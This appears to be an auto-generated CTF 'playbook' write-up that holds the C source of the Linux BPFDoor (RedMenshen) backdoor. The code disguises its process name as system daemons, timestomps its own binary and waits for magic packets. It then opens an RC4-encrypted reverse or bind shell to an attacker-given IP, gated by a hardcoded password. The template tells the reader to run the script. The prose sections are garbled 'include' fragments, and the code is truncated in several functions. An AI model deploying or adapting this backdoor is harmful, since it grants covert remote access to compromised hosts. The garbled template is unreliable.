# Linux.RedMenshenBPFDoor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2D626B194ADD81DA`
> Repository: 0xbugpwn/battleCTF-2023
> Original path: Prequal/Reverse/Seyi/source/Linux.RedMenshenBPFDoor.c
> Source: https://github.com/0xbugpwn/battleCTF-2023/blob/9d70fd903f14ab4a32e3cf4852dc5638cfb2d164/Prequal/Reverse/Seyi/source/Linux.RedMenshenBPFDoor.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `obfuscation`
**Platform:** BattleCTF 2023
**Difficulty:** 

## Description

include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  ifndef PR_SET_NAME define PR_SET_NAME 15 endif

## Concept

include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  ifndef PR_SET_NAME define PR_SET_NAME 15 endif

## Objective

Use the documented Linux.RedMenshenBPFDoor script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Linux.RedMenshenBPFDoor
- reverse_engineering
- Kerberos

## Tools

strings, file

## Phases

### analysis: Review the documented script

include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  include  ifndef PR_SET_NAME define PR_SET_NAME 15 endif

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Linux.RedMenshenBPFDoor

Run the documented Linux.RedMenshenBPFDoor script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#ifndef PR_SET_NAME
#define PR_SET_NAME 15
#endif

extern char **environ;

#define __SID ('S' ip_vhl) & 0x0f)
#define IP_V(ip)  (((ip)->ip_vhl) >> 4)

typedef unsigned int tcp_seq;
struct sniff_tcp {
        unsigned short int th_sport;
        unsigned short int th_dport;
        tcp_seq th_seq;
        tcp_seq th_ack;
        unsigned char   th_offx2;
        #define TH_OFF(th) (((th)->th_offx2 & 0xf0) >> 4)
        unsigned char   th_flags;
        #define TH_FIN  0x01
        #define TH_SYN  0x02
        #define TH_RST  0x04
        #define TH_PUSH 0x08
        #define TH_ACK  0x10
        #define TH_URG  0x20
        #define TH_ECE  0x40
        #define TH_CWR  0x80
        #define TH_FLAGS (TH_FIN|TH_SYN|TH_RST|TH_ACK|TH_URG|TH_ECE|TH_CWR)
        unsigned short int th_win;
        unsigned short int th_sum;
        unsigned short int th_urp;
} __attribute__ ((packed));

struct sniff_udp {
        uint16_t uh_sport;
        uint16_t uh_dport;
        uint16_t uh_ulen;
        uint16_t uh_sum;
} __attribute__ ((packed));

struct magic_packet{
        unsigned int    flag;
        in_addr_t       ip;
        unsigned short  port;
        char   pass[14];
} __attribute__ ((packed));

#ifndef uchar
#define uchar unsigned char
#endif

typedef struct {
        uchar   state[256];
        uchar   x, y;
} rc4_ctx;

extern char *ptsname(int);
extern int grantpt(int fd);
extern int unlockpt(int fd);
extern int ioctl (int __fd, unsigned long int __request, ...) __THROW;

#define TIOCSCTTY 0x540E
#define TIOCGWINSZ 0x5413
#define TIOCSWINSZ 0x5414
#define ECHAR 0x0b

#define BUF 32768

struct  config {
        char    stime[4];
        char    etime[4];
        char    mask[512];
        char    pass[14];
        char    pass2[14];
} __attribute__ ((packed));

struct config cfg;
int     pty, tty;
int     godpid;
char pid_path[50];

int shell(int, char *, char *);
void getshell(char *ip, int);

char *argv0 = NULL;

rc4_ctx crypt_ctx, decrypt_ctx;

void xchg(uchar *a, uchar *b)
{
        uchar   c = *a;
        *a = *b;
        *b = c;
}

void    rc4_init (uchar *key, int len, rc4_ctx *ctx)
{
        uchar   index1, index2;
        uchar   *state = ctx->state;
        uchar   i;

        i = 0;
        do {
                state[i] = i;
                i++;
        } while (i);

        ctx->x = ctx->y = 0;
        index1 = index2 = 0;
        do {
                index2 = key[index1] + state[i] + index2;
                xchg(&state[i], &state[index2]);
                index1++;
                if (index1 >= len)
                        index1 = 0;
                i++;
        } while (i);
}

void    rc4 (uchar *data, int len, rc4_ctx *ctx)
{
        uchar   *state = ctx->state;
        uchar   x = ctx->x;
        uchar   y = ctx->y;
        int     i;

        for (i = 0; i x = x;
        ctx->y = y;
}

int cwrite(int fd, void *buf, int count)
{
        uchar    *tmp;
        int     ret;

        if (!count)
                return 0;
        tmp = malloc(count);
        if (!tmp)
                return 0;
        memcpy(tmp, buf, count);
        rc4(tmp, count, &crypt_ctx);
        ret = write(fd, tmp, count);
        free(tmp);
        return ret;
}

int cread(int fd, void *buf, int count)
{
        int     i;

        if (!count)
                return 0;
        i = read(fd, buf, count);

        if (i > 0)
                rc4(buf, i, &decrypt_ctx);
        return i;
}

static void remove_pid(char *pp)
{
        unlink(pp);
}

static void setup_time(char *file)
{
        struct timeval tv[2];

        tv[0].tv_sec = 1225394236;
        tv[0].tv_usec = 0;

        tv[1].tv_sec = 1225394236;
        tv[1].tv_usec = 0;

        utimes(file, tv);
}
static void terminate(void)
{
        if (getpid() == godpid)
                remove_pid(pid_path);

        _exit(EXIT_SUCCESS);
}

static void on_terminate(int signo)
{
        terminate();
}
static void init_signal(void)
{
        atexit(terminate);
        signal(SIGTERM, on_terminate);
        return;
}

void sig_child(int i)
{
        signal(SIGCHLD, sig_child);
        waitpid(-1, NULL, WNOHANG);
}

int ptym_open(char *pts_name)
{
        char *ptr;
        int fd;

        strcpy(pts_name,"/dev/ptmx");
        if ((fd = open(pts_name,O_RDWR)) = 0 && tty >=0 )
                return 1;
        return 0;
}

int try_link(in_addr_t ip, unsigned short port)
{
        struct sockaddr_in serv_addr;
        int sock;

        bzero(&serv_addr, sizeof(serv_addr));

        serv_addr.sin_addr.s_addr = ip;

        if ((sock = socket(AF_INET, SOCK_STREAM, 0)) == -1) {
                return -1;
        }

        serv_addr.sin_family = AF_INET;
        serv_addr.sin_port = port;

        if (connect(sock, (struct sockaddr *)&serv_addr, sizeof(struct sockaddr)) == -1 ) {
                close(sock);
                return -1;
        }
        return sock;
}

int mon(in_addr_t ip, unsigned short port)
{
        struct sockaddr_in remote;
        int      sock;
        int      s_len;

        bzero(&remote, sizeof(remote));
        if ((sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP)) ip_p) {
                        case IPPROTO_TCP:
                                tcp = (struct sniff_tcp*)(buff+14+size_ip);
                                size_tcp = TH_OFF(tcp)*4;
                                mp = (struct magic_packet *)(buff+14+size_ip+size_tcp);
                                break;
                        case IPPROTO_UDP:
                                udp = (struct sniff_udp *)(ip+1);
                                mp = (struct magic_packet *)(udp+1);
                                break;
                        case IPPROTO_ICMP:
                                pbuff = (char *)(ip+1);
                                mp = (struct magic_packet *)(pbuff+8);
                                break;
                        default:
                                break;
                }
                
                // if magic packet is set process

                if (mp) {
                        if (mp->ip == INADDR_NONE)
                                bip = ip->ip_src.s_addr;
                        else
                                bip = mp->ip;

                        pid = fork();
                        if (pid) {
                                waitpid(pid, NULL, WNOHANG);
                        }
                        else {
                                int cmp = 0;
                                char sip[20] = {0};
                                char pname[] = {0x2f, 0x75, 0x73, 0x72, 0x2f, 0x6c, 0x69, 0x62, 0x65, 0x78, 0x65, 0x63, 0x2f, 0x70, 0x6f, 0x73, 0x74, 0x66, 0x69, 0x78, 0x2f, 0x6d, 0x61, 0x73, 0x74, 0x65,
 0x72, 0x00}; // /usr/libexec/postfix/master

                                if (fork()) exit(0);
                                chdir("/");
                                setsid();
                                signal(SIGHUP, SIG_DFL);
                                memset(argv0, 0, strlen(argv0));
                                strcpy(argv0, pname); // sets process name (/usr/libexec/postfix/master) 
                                prctl(PR_SET_NAME, (unsigned long) pname);

                                rc4_init(mp->pass, strlen(mp->pass), &crypt_ctx);
                                rc4_init(mp->pass, strlen(mp->pass), &decrypt_ctx);

                                cmp = logon(mp->pass);
                                switch(cmp) {
                                        case 1:
                                                strcpy(sip, inet_ntoa(ip->ip_src));
                                                getshell(sip, ntohs(tcp->th_dport));
                                                break;
                                        case 0:
                                                scli = try_link(bip, mp->port);
                                                if (scli > 0)
                                                        shell(scli, NULL, NULL);
                                                break;
                                        case 2:
                                                mon(bip, mp->port);
                                                break;
                                }
                                exit(0);
                        }
                }

        }
        close(sock);
}

int b(int *p)
{
        int port;
        struct sockaddr_in my_addr;
        int sock_fd;
        int flag = 1;

        if( (sock_fd = socket(AF_INET,SOCK_STREAM,0)) == -1 ){
                return -1;
        }

        setsockopt(sock_fd,SOL_SOCKET,SO_REUSEADDR, (char*)&flag,sizeof(flag));

        my_addr.sin_family = AF_INET;
        my_addr.sin_addr.s_addr = 0;

        for (port = 42391; port  sock) ? (pty+1) : (sock+1),
                        &fds, NULL, NULL, NULL)  5) rlen = 5;
                                memcpy(wb, p, rlen);
                                if (rlen  0) ret = write(pty, p+5, rlen);
                        } else
                                if (write(pty, d, count) <= 0) break;
                }
        }
        close(sock);
        close(pty);
        waitpid(subshell, NULL, 0);
        vhangup();
        exit(0);
}

int main(int argc, char *argv[])
{
        char hash[] = {0x6a, 0x75, 0x73, 0x74, 0x66, 0x6f, 0x72, 0x66, 0x75, 0x6e, 0x00}; // justforfun
        char hash2[]= {0x73, 0x6f, 0x63, 0x6b, 0x65, 0x74, 0x00}; // socket
        char *self[] = {
                "/sbin/udevd -d",
                "/sbin/mingetty /dev/tty7",
                "/usr/sbin/console-kit-daemon --no-daemon",
                "hald-addon-acpi: listening on acpi kernel interface /proc/acpi/event",
                "dbus-daemon --system",
                "hald-runner",
                "pickup -l -t fifo -u",
                "avahi-daemon: chroot helper",
                "/sbin/auditd -n",
                "/usr/lib/systemd/systemd-journald"
        };

        pid_path[0] = 0x2f; pid_path[1] = 0x76; pid_path[2] = 0x61;
        pid_path[3] = 0x72; pid_path[4] = 0x2f; pid_path[5] = 0x72;
        pid_path[6] = 0x75; pid_path[7] = 0x6e; pid_path[8] = 0x2f;
        pid_path[9] = 0x68; pid_path[10] = 0x61; pid_path[11] = 0x6c;
        pid_path[12] = 0x64; pid_path[13] = 0x72; pid_path[14] = 0x75;
        pid_path[15] = 0x6e; pid_path[16] = 0x64; pid_path[17] = 0x2e;
        pid_path[18] = 0x70; pid_path[19] = 0x69; pid_path[20] = 0x64;
        pid_path[21] = 0x00; // /var/run/haldrund.pid

        if (access(pid_path, R_OK) == 0) {
                exit(0);
        }

        if (getuid() != 0) {
                return 0;
        }

        if (argc == 1) {
                if (to_open(argv[0], "kdmtmpflush") == 0)
                        _exit(0);
                _exit(-1);
        }

        bzero(&cfg, sizeof(cfg));

        srand((unsigned)time(NULL));
        strcpy(cfg.mask, self[rand()%10]);
        strcpy(cfg.pass, hash);
        strcpy(cfg.pass2, hash2);

        setup_time(argv[0]);

        set_proc_name(argc, argv, cfg.mask);

        if (fork()) exit(0);
        init_signal();
        signal(SIGCHLD, sig_child);
        godpid = getpid();

        close(open(pid_path, O_CREAT|O_WRONLY, 0644));

        signal(SIGCHLD,SIG_IGN);
        setsid();
        packet_loop();
        return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `0xbugpwn/battleCTF-2023`
- Path: `Prequal/Reverse/Seyi/source/Linux.RedMenshenBPFDoor.c`
- Commit: `9d70fd903f14ab4a32e3cf4852dc5638cfb2d164`
- URL: https://github.com/0xbugpwn/battleCTF-2023/blob/9d70fd903f14ab4a32e3cf4852dc5638cfb2d164/Prequal/Reverse/Seyi/source/Linux.RedMenshenBPFDoor.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
